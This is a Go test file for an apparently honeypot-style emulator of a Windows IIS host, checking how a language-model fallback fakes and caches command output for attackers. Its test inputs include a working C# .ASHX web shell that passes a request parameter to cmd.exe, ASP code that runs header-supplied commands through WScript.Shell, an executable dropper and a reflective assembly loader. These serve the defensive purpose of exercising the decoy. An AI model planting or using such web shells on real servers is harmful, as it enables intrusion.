package core

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"regexp"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"labrea/internal/model"
	"labrea/internal/shell"
)

// A unit is marked asked before the call, in one step: a request running at the same time does
// not ask it again, even one that started first and reaches it later. A call that got no reply (an
// HTTP error) is asked once more by a later request, and not after a second such call; one that
// got a reply is not asked again. A Windows script, program or assembly unit may take a longer
// reply than a command.
func TestFallbackAsksOnce(t *testing.T) {
	release, started := make(chan struct{}), make(chan struct{}, 1)
	var mu sync.Mutex
	calls := map[string]int{}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Messages []struct{ Content string } `json:"messages"`
		}
		json.NewDecoder(r.Body).Decode(&body)
		user := body.Messages[len(body.Messages)-1].Content
		mu.Lock()
		calls[user]++
		n := calls[user]
		mu.Unlock()
		switch {
		case user == "slow":
			started <- struct{}{}
			<-release
		case user == "flaky" && n == 1, user == "down":
			http.Error(w, "busy", http.StatusServiceUnavailable)
			return
		}
		w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"stdout\": \"ok\", \"exit\": 0}"}}],"usage":{"total_tokens":10}}`))
	}))
	var once sync.Once
	free := func() { once.Do(func() { close(release) }) }
	t.Cleanup(srv.Close)
	t.Cleanup(free) // runs first: a failed test does not leave the handler waiting
	s := &Server{T: NewTracker(DefaultBudget, nil), Tel: NewTelemetry(io.Discard)}
	var err error
	if s.Model, err = model.New(srv.URL+"/v1", "any-model", "k"); err != nil {
		t.Fatal(err)
	}
	a, _ := s.T.Resolve(nil, "ua:lab|203.0.113.5")
	m := hostModel{
		prompt: func(u string) (string, string, bool) { return "system", u, true },
		parse:  func(u, reply string) (shell.Answer, bool) { return shell.Answer{Stdout: "ok\n"}, true },
	}
	ctx := t.Context()
	first := make(chan bool)
	go func() { first <- s.fallback(ctx, a, "web", []string{"slow", "next"}, m) }()
	<-started
	// The second request skips "slow", which the first is asking, and asks "next" first.
	if !s.fallback(ctx, a, "web", []string{"slow", "next"}, m) {
		t.Error("second request: no answer")
	}
	free()
	if !<-first {
		t.Error("first request: no answer")
	}
	for i, want := range []bool{false, true, false} {
		if got := s.fallback(ctx, a, "web", []string{"flaky"}, m); got != want {
			t.Errorf("flaky %d: %v", i, got)
		}
	}
	for range 4 { // a model that never answers the unit: two calls, then no more
		if s.fallback(ctx, a, "web", []string{"down"}, m) {
			t.Error("down: an answer")
		}
	}
	// The pages one fetch serves share one count: two pages with two new units each make 3 calls.
	fctx := context.WithValue(ctx, callsKey{}, new(atomic.Int32))
	if !s.fallback(fctx, a, "web", []string{"n1", "n2"}, m) || !s.fallback(fctx, a, "web", []string{"n3", "n4"}, m) {
		t.Error("nested: no answer")
	}
	mu.Lock()
	if calls["slow"] != 1 || calls["next"] != 1 || calls["flaky"] != 2 || calls["down"] != 2 || calls["n3"] != 1 || calls["n4"] != 0 {
		t.Errorf("model calls %v", calls)
	}
	mu.Unlock()
	if wm := winModelOf(nil); wm.replyTokens("\x00program: {\"sha256\":\"ab\"}") != 2000 || wm.replyTokens(`program: {"sha256":"ab"}`) != 600 || wm.replyTokens("powershell: x") != 2000 ||
		wm.replyTokens("whoami") != 600 || m.replyTokens("x") != 600 {
		t.Error("reply tokens")
	}
}

// The client hanging up does not end a model call (a bot's timeout is often shorter than the
// model's reply): the answer is kept, and the next request has it with no second call. A deadline
// the caller set (an SSH command's) still ends the call.
func TestFallbackOutlivesHangUp(t *testing.T) {
	started, release := make(chan struct{}, 1), make(chan struct{})
	var n atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Messages []struct{ Content string } `json:"messages"`
		}
		json.NewDecoder(r.Body).Decode(&body)
		if body.Messages[len(body.Messages)-1].Content == "late" {
			<-r.Context().Done() // never answers: only the caller's deadline ends the call
			return
		}
		n.Add(1)
		started <- struct{}{}
		<-release
		w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"{\"stdout\": \"ok\", \"exit\": 0}"}}],"usage":{"total_tokens":10}}`))
	}))
	var once sync.Once
	free := func() { once.Do(func() { close(release) }) }
	t.Cleanup(srv.Close)
	t.Cleanup(free)
	s := &Server{T: NewTracker(DefaultBudget, nil), Tel: NewTelemetry(io.Discard)}
	var err error
	if s.Model, err = model.New(srv.URL+"/v1", "any-model", "k"); err != nil {
		t.Fatal(err)
	}
	a, _ := s.T.Resolve(nil, "ua:lab|203.0.113.6")
	m := hostModel{
		prompt: func(u string) (string, string, bool) { return "system", u, true },
		parse:  func(u, reply string) (shell.Answer, bool) { return shell.Answer{Stdout: "ok\n"}, true },
	}
	ctx, hangUp := context.WithCancel(t.Context())
	done := make(chan bool)
	go func() { done <- s.fallback(ctx, a, "web", []string{"call"}, m) }()
	<-started
	hangUp() // the client goes away while the model is still answering
	select { // a call the hang-up cut returns at once, before the model answers
	case <-done:
		t.Fatal("the hang-up cut the model call")
	case <-time.After(200 * time.Millisecond):
	}
	free()
	if !<-done {
		t.Fatal("the hang-up cut the model call")
	}
	if s.fallback(t.Context(), a, "web", []string{"call"}, m) || n.Load() != 1 {
		t.Errorf("asked again after the answer was kept: %d calls", n.Load())
	}
	dctx, stop := context.WithTimeout(t.Context(), 100*time.Millisecond)
	defer stop()
	start := time.Now()
	if s.fallback(dctx, a, "web", []string{"late"}, m) || time.Since(start) > 5*time.Second {
		t.Errorf("the caller's deadline did not end the call: %v", time.Since(start))
	}
}

// The docs say what the model fallback changes: a NemesIIS call gives Nothing only when the model
// does not answer it, the plug-in header names the model's replies and the install that turns it on,
// and the model's text becomes no shared world data but may become an answer's files.
func TestModelDocs(t *testing.T) {
	read := func(f string) string {
		b, err := os.ReadFile(f)
		if err != nil {
			t.Fatal(err)
		}
		return strings.Join(strings.Fields(string(b)), " ")
	}
	readme, plugin := read("../../README.md"), read("../../plugins/iis-nemesiis/plugin.yaml")
	for _, bad := range []string{"`invokes` and gives `Nothing`. ", "never becomes world data", "never turned into world data"} {
		if strings.Contains(readme, bad) {
			t.Errorf("README says %q", bad)
		}
	}
	for _, want := range []string{"gives `Nothing` unless the model answers it", "can only become the content of up to 4 files of 4 KiB"} {
		if !strings.Contains(readme, want) {
			t.Errorf("README does not say %q", want)
		}
	}
	if !strings.Contains(plugin, "replies the model writes") {
		t.Error("plugin.yaml header does not name the model's replies")
	}
}

// toolModel is a fake model provider for the attacker's tools: an assembly call returns a line
// (an invented address for the member "Bad", which the checks reject), a program prints a line and
// writes C:\Users\Public\system.txt.
type toolModel struct {
	mu      sync.Mutex
	prompts []string
	reply   func(system, user string) string // a test's own reply; "" for the default
}

func (m *toolModel) calls() int {
	m.mu.Lock()
	defer m.mu.Unlock()
	return len(m.prompts)
}

func (m *toolModel) start(t *testing.T) *httptest.Server {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Messages []struct{ Content string } `json:"messages"`
		}
		json.NewDecoder(r.Body).Decode(&body)
		if len(body.Messages) < 2 {
			t.Errorf("messages: %+v", body.Messages)
			return
		}
		system, user := body.Messages[0].Content, body.Messages[1].Content
		m.mu.Lock()
		m.prompts = append(m.prompts, system+"\n"+user)
		m.mu.Unlock()
		content := `{"stdout": "[+] 3 sessions", "exit": 0}`
		switch {
		case strings.Contains(user, `"member":"Bad"`):
			content = `{"stdout": "connected to 198.51.100.7", "exit": 0}`
		case strings.Contains(system, "one program a session dropped there"):
			content = `{"stdout": "[*] done", "exit": 0, "files": [{"path": "C:\\Users\\Public\\system.txt", "content": "token ok\n"}]}`
		}
		if m.reply != nil {
			if c := m.reply(system, user); c != "" {
				content = c
			}
		}
		out, _ := json.Marshal(map[string]any{"choices": []any{map[string]any{"message": map[string]any{"role": "assistant", "content": content}}},
			"usage": map[string]any{"total_tokens": 900}})
		w.Write(out)
	}))
	t.Cleanup(srv.Close)
	return srv
}

// The model's view of the web host lists the request's own connection and the app pool's database
// connection, as netstat does, for a command sent through NemesIIS and through an uploaded web
// shell; a reply that shows the request's row is kept.
func TestModelConnectionsInView(t *testing.T) {
	row := regexp.MustCompile(`([\d.]+):80 to ([\d.]+):(\d+) \(PID 4\)`)
	table := func(system, user string) string {
		m := row.FindStringSubmatch(user)
		if !strings.Contains(user, "Get-NetTCPConnection") || m == nil {
			return ""
		}
		b, _ := json.Marshal(map[string]any{"stdout": fmt.Sprintf("%s 80 %s %s Established Internet 4\n", m[1], m[2], m[3]), "exit": 0})
		return string(b)
	}
	cmd := `powershell -c "Get-NetTCPConnection -State Established"`
	check := func(name string, fake *toolModel, web, remote, body string) {
		t.Helper()
		if fake.calls() != 1 {
			t.Fatalf("%s: %d model calls, body %q", name, fake.calls(), body)
		}
		if p := fake.prompts[0]; !strings.Contains(p, web+":80 to "+remote+" (PID 4)") || !strings.Contains(p, ":5432 (PID 4872)") {
			t.Errorf("%s: prompt:\n%s", name, p)
		}
		host, port, _ := net.SplitHostPort(remote)
		if got := strings.ReplaceAll(body, "\r\n", "\n"); got != fmt.Sprintf("%s 80 %s %s Established Internet 4\n", web, host, port) {
			t.Errorf("%s: body %q", name, body)
		}
	}
	start := func(fake *toolModel, s *Server) {
		var err error
		fake.reply = table
		if s.Model, err = model.New(fake.start(t).URL+"/v1", "any-model", "k"); err != nil {
			t.Fatal(err)
		}
	}

	var nf toolModel
	n := newNemTest(t)
	start(&nf, n.s)
	web := n.s.P.world.WinHost(n.s.P.world.Web.Host).Addr
	r := n.send("GET", "lab-conn", nil, false, []string{`Response.Write(CreateObject("WScript.Shell").Exec(HttpContext.Current.Request.Headers("X-C")).StdOut.ReadAll())`}, "X-C", cmd)
	check("NemesIIS", &nf, web, "192.0.2.1:1234", r.Body.String())

	var wf toolModel
	s, _ := netServer(t)
	start(&wf, s)
	page := ""
	for _, pl := range s.enabled {
		for _, m := range pl.Modules {
			if m.Respond.Kind == "upload" {
				page = m.Match.Path
			}
		}
	}
	var form bytes.Buffer
	mw := multipart.NewWriter(&form)
	fw, _ := mw.CreateFormFile("document", "mc.ASHX") // the upload's extension check is case-sensitive
	fw.Write([]byte("<%@ WebHandler Language=\"C#\" Class=\"H\" %>\nusing System.Diagnostics;\npublic class H : System.Web.IHttpHandler { public void ProcessRequest(System.Web.HttpContext c) {\n" +
		" var p = new ProcessStartInfo(\"cmd.exe\", \"/c \" + c.Request[\"c\"]); p.UseShellExecute = false; p.RedirectStandardOutput = true;\n" +
		" c.Response.Write(Process.Start(p).StandardOutput.ReadToEnd()); }\n public bool IsReusable { get { return false; } } }"))
	mw.Close()
	up := httptest.NewRequest("POST", page, &form)
	up.RemoteAddr = "192.0.2.99:40000"
	up.Header.Set("User-Agent", "model-conn-test")
	up.Header.Set("Content-Type", mw.FormDataContentType())
	rec := httptest.NewRecorder()
	s.ServeHTTP(rec, up)
	m := regexp.MustCompile(`href="([^"]+mc\.ASHX)"`).FindStringSubmatch(rec.Body.String())
	if m == nil {
		t.Fatalf("upload to %s: %d, no shell named", page, rec.Code)
	}
	run := httptest.NewRequest("POST", m[1], strings.NewReader(url.Values{"c": {cmd}}.Encode()))
	run.RemoteAddr = "192.0.2.99:40123"
	run.Header.Set("User-Agent", "model-conn-test")
	run.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	rec = httptest.NewRecorder()
	s.ServeHTTP(rec, run)
	check("web shell", &wf, s.P.world.WinHost(s.P.world.Web.Host).Addr, run.RemoteAddr, rec.Body.String())
}

// A cached answer that shows the request's connection shows the connection of the request that
// uses it: a second request from another client port gets its own port, with no new model call.
func TestModelAnswerConnCached(t *testing.T) {
	row := regexp.MustCompile(`([\d.]+):80 to ([\d.]+):(\d+) \(PID 4\)`)
	fake := toolModel{reply: func(system, user string) string {
		m := row.FindStringSubmatch(user)
		if m == nil {
			return ""
		}
		b, _ := json.Marshal(map[string]any{"stdout": fmt.Sprintf("%s 80 %s %s Established Internet 4\n", m[1], m[2], m[3]), "exit": 0})
		return string(b)
	}}
	n := newNemTest(t)
	var err error
	if n.s.Model, err = model.New(fake.start(t).URL+"/v1", "any-model", "k"); err != nil {
		t.Fatal(err)
	}
	web := n.s.P.world.WinHost(n.s.P.world.Web.Host).Addr
	code := []string{`Response.Write(CreateObject("WScript.Shell").Exec(HttpContext.Current.Request.Headers("X-C")).StdOut.ReadAll())`}
	for _, port := range []string{"50001", "50002"} {
		req := httptest.NewRequest("GET", nemPath(code...), nil)
		req.RemoteAddr = "192.0.2.1:" + port
		req.Header.Set("User-Agent", "lab-conn-cache")
		req.Header.Set("X-C", `powershell -c "Get-NetTCPConnection -State Established"`)
		rec := httptest.NewRecorder()
		n.s.handle(rec, req)
		if got := strings.ReplaceAll(rec.Body.String(), "\r\n", "\n"); got != web+" 80 192.0.2.1 "+port+" Established Internet 4\n" || fake.calls() != 1 {
			t.Errorf("port %s: %q, %d model calls", port, rec.Body, fake.calls())
		}
	}
}

// Windows answers are the account's: a program the app pool ran through NemesIIS is asked again
// when an administrator runs it over WinRM, and that prompt names the administrator. Each account
// then keeps its own answer.
func TestModelAnswersPerAccount(t *testing.T) {
	var fake toolModel
	n := newNemTest(t)
	var err error
	if n.s.Model, err = model.New(fake.start(t).URL+"/v1", "any-model", "k"); err != nil {
		t.Fatal(err)
	}
	pe := nemPE(0x8664, false, "")
	form := []byte("d=" + url.QueryEscape(base64.StdEncoding.EncodeToString(pe)))
	drop := []string{`System.IO.File.WriteAllBytes("C:\Windows\Tasks\b.exe",Convert.FromBase64String(HttpContext.Current.Request.Form("d")))`, `HttpContext.Current.Response.Write("W_OK")`}
	run := []string{`Response.Write(CreateObject("WScript.Shell").Exec(HttpContext.Current.Request.Headers("X-C")).StdOut.ReadAll())`}
	line := `cmd /c C:\Windows\Tasks\b.exe -x`
	if r := n.send("POST", "lab-acct", form, false, drop, "Content-Type", "application/x-www-form-urlencoded"); r.Body.String() != "W_OK" {
		t.Fatalf("drop: %d %q", r.Code, r.Body)
	}
	if r := n.send("GET", "lab-acct", nil, false, run, "X-C", line); r.Body.String() != "[*] done\r\n" || fake.calls() != 1 {
		t.Fatalf("app pool: %q, %d model calls", r.Body, fake.calls())
	}
	a, _ := n.s.T.Resolve(nil, "ua:lab-acct|192.0.2.1")
	a = n.s.T.Root(a)
	web := n.s.P.world.Web.Host
	u := n.s.winRunView(a, web).Dom.User("svc_settle") // an administrator of the web host
	if u == nil {
		t.Fatal("no svc_settle")
	}
	sess := &winrmSess{user: u, host: web}
	req := httptest.NewRequest("POST", "/wsman", nil)
	req.RemoteAddr = "192.0.2.1:50100"
	for i := range 2 {
		if out := n.s.winrmExec(req, a, sess, line, ""); out.Stdout != "[*] done\r\n" || fake.calls() != 2 {
			t.Fatalf("winrm %d: %+v, %d model calls", i, out, fake.calls())
		}
	}
	if p := fake.prompts[0]; !strings.Contains(p, `Account: iis apppool\bwpay`) {
		t.Errorf("first prompt:\n%s", p)
	}
	if p := fake.prompts[1]; !strings.Contains(p, `Account: bwpay\svc_settle`) || strings.Contains(p, "Account: iis apppool") {
		t.Errorf("second prompt:\n%s", p)
	}
	if r := n.send("GET", "lab-acct", nil, false, run, "X-C", line); r.Body.String() != "[*] done\r\n" || fake.calls() != 2 {
		t.Errorf("app pool again: %q, %d model calls", r.Body, fake.calls())
	}
}

// The attacker's loader: a late-bound call on what an uploaded assembly made. With a model, the page
// holds the model's text, and the poller's identical request makes no new model call; an answer
// the checks reject gives Nothing, as before, and is not asked again; one request asks at most 3.
func TestModelAssemblyCallThroughNemesIIS(t *testing.T) {
	var fake toolModel
	n := newNemTest(t)
	var err error
	if n.s.Model, err = model.New(fake.start(t).URL+"/v1", "any-model", "k"); err != nil {
		t.Fatal(err)
	}
	asm := nemPE(0x8664, true, "lab-model-asm")
	sum := sha256.Sum256(asm)
	sha := hex.EncodeToString(sum[:])
	store := []string{`HttpRuntime.Cache("ix")=HttpContext.Current.Request.BinaryRead(HttpContext.Current.Request.ContentLength)`, `HttpContext.Current.Response.Write("B_OK")`}
	if r := n.send("POST", "lab-model", asm, false, store, "Content-Type", "application/octet-stream"); r.Code != 200 || r.Body.String() != "B_OK" {
		t.Fatalf("store: %d %q", r.Code, r.Body)
	}
	loader := func(member string) []string {
		return []string{`Dim r=HttpContext.Current.Response`,
			`r.Write(CallByName(CallByName(Reflection.Assembly.Load(HttpRuntime.Cache("ix")),"CreateInstance",1,"R"),"` + member + `",1))`}
	}
	for i := range 2 {
		if r := n.send("GET", "lab-model", nil, false, loader("RunMulti")); r.Code != 200 || r.Body.String() != "[+] 3 sessions" || fake.calls() != 1 {
			t.Fatalf("request %d: %d %q, %d model calls", i, r.Code, r.Body, fake.calls())
		}
	}
	if p := fake.prompts[0]; strings.Contains(p, sha) || strings.Contains(p, "lab-model-asm") || !strings.Contains(p, `Windows PE, machine "x86-64", .NET assembly`) ||
		!strings.Contains(p, `{"type":"R","member":"RunMulti","args":[]}`) {
		t.Errorf("prompt:\n%s", p)
	}
	ev := n.events("model")
	if len(ev) != 1 {
		t.Fatalf("model events: %v", ev)
	}
	// The unit is logged without its NUL mark, which a JSON store such as PostgreSQL jsonb refuses.
	if unit, _ := ev[0]["unit"].(string); ev[0]["accepted"] != true || !strings.HasPrefix(unit, "assembly: {") || ev[0]["kind"] != "assembly" {
		t.Fatalf("model event: %v", ev[0])
	}
	if strings.Contains(n.log.String(), `\u0000`) {
		t.Error("a NUL in telemetry")
	}
	for i := range 2 {
		if r := n.send("GET", "lab-model", nil, false, loader("Bad")); r.Code != 200 || r.Body.String() != "" || fake.calls() != 2 {
			t.Fatalf("rejected %d: %d %q, %d model calls", i, r.Code, r.Body, fake.calls())
		}
	}
	if ev = n.events("model"); len(ev) != 2 || ev[1]["accepted"] != false {
		t.Errorf("model events: %v", ev)
	}
	// Four new calls in one request: three are asked now, the fourth on the next request.
	many := []string{`HttpRuntime.Cache("q")=CallByName(Reflection.Assembly.Load(HttpRuntime.Cache("ix")),"CreateInstance",1,"Q")`, `Dim r=HttpContext.Current.Response`}
	for _, m := range []string{"M1", "M2", "M3", "M4"} {
		many = append(many, `r.Write(CallByName(HttpRuntime.Cache("q"),"`+m+`",1))`)
	}
	if r := n.send("GET", "lab-model", nil, false, many); r.Body.String() != strings.Repeat("[+] 3 sessions", 3) || fake.calls() != 5 {
		t.Errorf("first: %q, %d model calls", r.Body, fake.calls())
	}
	if r := n.send("GET", "lab-model", nil, false, many); r.Body.String() != strings.Repeat("[+] 3 sessions", 4) || fake.calls() != 6 {
		t.Errorf("second: %q, %d model calls", r.Body, fake.calls())
	}
}

// A dropped program started with Start-Process -RedirectStandardOutput: the model's output is in
// the file, and the file the answer writes is in the session, written each time the program runs
// (a del does not lose it). With no model the old answers stay:
// the call gives Nothing, the program prints nothing, and no model event is logged.
func TestModelProgramThroughNemesIIS(t *testing.T) {
	pe := nemPE(0x8664, false, "")
	form := []byte("d=" + url.QueryEscape(base64.StdEncoding.EncodeToString(pe)))
	drop := []string{`System.IO.File.WriteAllBytes("C:\Windows\Tasks\b.exe",Convert.FromBase64String(HttpContext.Current.Request.Form("d")))`, `HttpContext.Current.Response.Write("W_OK")`}
	// The command and the paths come in headers: a backslash in the path is a path separator to IIS.
	run := []string{`Response.Write(CreateObject("WScript.Shell").Exec(HttpContext.Current.Request.Headers("X-C")).StdOut.ReadAll())`}
	cmd := `powershell -c "Start-Process C:\Windows\Tasks\b.exe -ArgumentList 'nopause' -RedirectStandardOutput C:\Windows\Temp\o.txt -Wait; Get-Content C:\Windows\Temp\o.txt"`
	read := []string{`Dim q=HttpContext.Current.Request`, `Response.Write(System.IO.File.ReadAllText(q.Headers("X-A")) & "|" & System.IO.File.ReadAllText(q.Headers("X-B")))`}
	for _, withModel := range []bool{true, false} {
		var fake toolModel
		n := newNemTest(t)
		if withModel {
			var err error
			if n.s.Model, err = model.New(fake.start(t).URL+"/v1", "any-model", "k"); err != nil {
				t.Fatal(err)
			}
		}
		if r := n.send("POST", "lab-prog", form, false, drop, "Content-Type", "application/x-www-form-urlencoded"); r.Code != 200 || r.Body.String() != "W_OK" {
			t.Fatalf("drop: %d %q", r.Code, r.Body)
		}
		r := n.send("GET", "lab-prog", nil, false, run, "X-C", cmd)
		if !withModel {
			if r.Code != 200 || r.Body.String() != "" || len(n.events("model")) != 0 {
				t.Errorf("no model: %d %q %v", r.Code, r.Body, n.events("model"))
			}
			continue
		}
		if r.Code != 200 || r.Body.String() != "[*] done\r\n" || fake.calls() != 1 {
			t.Fatalf("run: %d %q, %d model calls", r.Code, r.Body, fake.calls())
		}
		if r = n.send("GET", "lab-prog", nil, false, read, "X-A", `C:\Windows\Temp\o.txt`, "X-B", `C:\Users\Public\system.txt`); r.Body.String() != "[*] done\r\n|token ok\r\n" {
			t.Errorf("files: %d %q", r.Code, r.Body)
		}
		ev := n.events("model")
		if len(ev) != 1 {
			t.Fatalf("model events: %v", ev)
		}
		unit, _ := ev[0]["unit"].(string)
		files, _ := ev[0]["files"].([]any)
		if ev[0]["accepted"] != true || !strings.HasPrefix(unit, "program: {") || ev[0]["kind"] != "program" || !slices.Equal(files, []any{`C:\Users\Public\system.txt`}) {
			t.Errorf("model event: %v", ev[0])
		}
		if strings.Contains(n.log.String(), `\u0000`) {
			t.Error("a NUL in telemetry")
		}
		if p := fake.prompts[0]; !strings.Contains(p, `"nopause"`) || !strings.Contains(p, `Windows PE, machine "x86-64", native code`) {
			t.Errorf("prompt:\n%s", p)
		}
		// The answer's file is written each time the cached answer is used: deleted, it is back when
		// the program runs again, with no new model call.
		n.send("GET", "lab-prog", nil, false, run, "X-C", `cmd /c del C:\Users\Public\system.txt`)
		if r = n.send("GET", "lab-prog", nil, false, read, "X-A", `C:\Windows\Temp\o.txt`, "X-B", `C:\Users\Public\system.txt`); strings.Contains(r.Body.String(), "token ok") {
			t.Fatalf("not deleted: %d %q", r.Code, r.Body)
		}
		if r = n.send("GET", "lab-prog", nil, false, run, "X-C", cmd); r.Body.String() != "[*] done\r\n" || fake.calls() != 1 {
			t.Fatalf("rerun: %d %q, %d model calls", r.Code, r.Body, fake.calls())
		}
		if r = n.send("GET", "lab-prog", nil, false, read, "X-A", `C:\Windows\Temp\o.txt`, "X-B", `C:\Users\Public\system.txt`); r.Body.String() != "[*] done\r\n|token ok\r\n" {
			t.Errorf("file not back: %d %q", r.Code, r.Body)
		}
		// A new unit's file appears when the program runs, not before it in the same command line.
		n.send("GET", "lab-prog", nil, false, run, "X-C", `cmd /c del C:\Users\Public\system.txt`)
		if r = n.send("GET", "lab-prog", nil, false, run, "X-C", `cmd /c type C:\Users\Public\system.txt & C:\Windows\Tasks\b.exe -x & type C:\Users\Public\system.txt`); r.Body.String() != "[*] done\r\ntoken ok\r\n" || fake.calls() != 2 {
			t.Errorf("new unit: %d %q, %d model calls", r.Code, r.Body, fake.calls())
		}
	}
}

// Over SSH, two bots that run one uncovered command as root on the database host, with the same
// records in the prompt (the maze gives most sessions their own peers: twins), print one model
// call's answer, the second with no budget spent, and model_shared names it. A bot logged on as
// postgres gets its own answer.
func TestModelAnswersSharedOverSSH(t *testing.T) {
	url, calls := answerModel(t, nil)
	p, err := LoadPersona("../../personas/brindlewood/persona.yaml", "../../plugins")
	if err != nil {
		t.Fatal(err)
	}
	log := &lockedBuf{}
	s := NewServer(p, NewTelemetry(log))
	s.Pool, s.NoDelay = pool, true
	if s.Model, err = model.New(url, "any-model", "k"); err != nil {
		t.Fatal(err)
	}
	host := p.DBHost()
	cmd := `python3 -c "import uuid; print(uuid.getnode())"`
	tw := twins(t, s, host, "root", cmd, 2)
	run := func(a *Adversary, user string) string {
		t.Helper()
		res, _ := s.sshRun(a, host, user, nil, cmd)
		return res.Stdout
	}
	first := run(tw[0], "root")
	b := tw[1]
	second := run(b, "root")
	if first != "answer-1\n" || second != first || calls.Load() != 1 {
		t.Fatalf("first %q, second %q, %d model calls", first, second, calls.Load())
	}
	if n, tok := spend(s, b); n != 0 || tok != 0 {
		t.Errorf("the second bot spent %d calls, %d tokens", n, tok)
	}
	if ev := eventsNamed(log, "model_shared"); len(ev) != 1 || ev[0]["adversary"] != s.T.Root(b).ID || !strings.HasPrefix(fmt.Sprint(ev[0]["unit"]), "python3 -c ") {
		t.Errorf("model_shared: %v", ev)
	}
	pgBot, _ := s.T.Resolve(nil, "ssh|198.51.100.73")
	if pg := run(pgBot, "postgres"); pg == first || calls.Load() != 2 {
		t.Errorf("postgres: %q, %d model calls", pg, calls.Load())
	}
}
